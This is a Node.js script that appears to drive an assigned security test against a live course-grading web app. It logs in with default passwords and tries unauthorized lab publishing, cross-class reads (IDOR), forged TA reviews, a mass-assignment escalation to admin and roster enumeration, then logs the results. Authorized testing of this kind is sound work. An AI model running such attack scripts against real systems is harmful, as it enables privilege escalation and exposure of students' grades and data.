// Exact driver for Attacks 5-7 (category E) against the live deployment.
// Node 20+, no dependencies. One request per 1.1 s (<= 1 req/s).
// Credentials come from the target's own PA3.md; no token or secret is stored here.
// Writes the observed transcript next to this file.
import { writeFileSync } from 'node:fs';

const BASE = 'https://leetkob-awad-26-kr.koreacentral.cloudapp.azure.com';
const sleep = (ms) => Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms);
const tokens = {};
const log = [];

async function call(attack, label, method, path, actor, body) {
  const at = new Date().toISOString();
  const res = await fetch(BASE + path, {
    method,
    headers: {
      ...(actor && tokens[actor] ? { Authorization: `Bearer ${tokens[actor]}` } : {}),
      ...(body ? { 'content-type': 'application/json' } : {}),
    },
    body: body ? JSON.stringify(body) : undefined,
  });
  const text = await res.text();
  let parsed;
  try {
    parsed = JSON.parse(text);
  } catch {
    parsed = text.slice(0, 200);
  }
  log.push({ attack, label, at, method, path, actor, status: res.status, body: parsed });
  console.log(
    `${at} ${attack} ${method} ${path} [${label}] -> ${res.status} ${JSON.stringify(parsed).slice(0, 200)}`,
  );
  await sleep(1100);
  return { status: res.status, body: parsed };
}

async function login(who, password = 'password123') {
  const at = new Date().toISOString();
  const res = await fetch(BASE + '/api/login', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: who, password }),
  });
  const body = await res.json();
  tokens[who] = body.token;
  log.push({
    attack: 'setup',
    label: `login ${who}`,
    at,
    status: res.status,
    body: { user: body.user },
  });
  await sleep(1100);
}

for (const who of ['admin', 'ta_a', 'ta_b', 'student_1', 'student_2']) await login(who);

// Attack 5 - publish while the gate is open.
await call('E1', 'lab 3 queue (pending review count)', 'GET', '/api/labs/3/queue', 'ta_a');
await call('E1', 'publish lab 3 as class-1 TA', 'POST', '/api/labs/3/publish', 'ta_a');
await call('E1', 'publish lab 3 as admin', 'POST', '/api/labs/3/publish', 'admin');
await call('E1', 'publish lab 3 as student_1', 'POST', '/api/labs/3/publish', 'student_1');
await call(
  'E1',
  'student_1 own grades before publish',
  'GET',
  '/api/classes/1/my-submissions',
  'student_1',
);

// Attack 6 - cross-class authorization / IDOR / mass assignment.
await call('E2', 'ta_b reads class-1 lab 1', 'GET', '/api/labs/1', 'ta_b');
await call('E2', 'ta_b reads class-1 review queue', 'GET', '/api/labs/1/queue', 'ta_b');
await call('E2', 'ta_b reads class-1 grade table', 'GET', '/api/labs/1/grades', 'ta_b');
await call('E2', 'ta_b publishes class-1 lab 1', 'POST', '/api/labs/1/publish', 'ta_b');
await call('E2', 'ta_b reads class-1 submission 286', 'GET', '/api/submissions/286', 'ta_b');
await call(
  'E2',
  'student_2 reads student_1 submission 286',
  'GET',
  '/api/submissions/286',
  'student_2',
);
await call(
  'E2',
  'student_1 posts a TA review decision',
  'POST',
  '/api/submissions/286/review',
  'student_1',
  {
    decision: 'confirm',
  },
);
await call('E2', 'ta_b reads admin user directory', 'GET', '/api/users', 'ta_b');
await call(
  'E2',
  'student_1 mass-assigns role=admin, classId=2',
  'PATCH',
  '/api/users/profile',
  'student_1',
  {
    role: 'admin',
    classId: 2,
  },
);
await call('E2', 'student_1 re-checks own identity', 'GET', '/api/me', 'student_1');
await call(
  'E2',
  'student_1 tries to enroll a student',
  'POST',
  '/api/classes/1/students',
  'student_1',
  {
    studentId: 5,
  },
);

// Attack 7 - cross-class roster enumeration (precondition of the takeover) + guard check.
await call('E3', 'ta_b lists /api/students', 'GET', '/api/students', 'ta_b');
await call('E3', 'student_1 lists /api/students', 'GET', '/api/students', 'student_1');
await call('E3', 'ta_b lists own class 2 students', 'GET', '/api/classes/2/students', 'ta_b');
await call('E3', 'ta_b lists class 1 students', 'GET', '/api/classes/1/students', 'ta_b');
await call('E3', 'admin lists /api/students (control)', 'GET', '/api/students', 'admin');
await call(
  'E3',
  'ta_b tries to enroll into class 1 (guard)',
  'POST',
  '/api/classes/1/students',
  'ta_b',
  {
    studentId: 8,
  },
);

writeFileSync(
  new URL('./e-observed-2026-12-08.json', import.meta.url),
  JSON.stringify({ generatedAt: new Date().toISOString(), log }, null, 1),
);
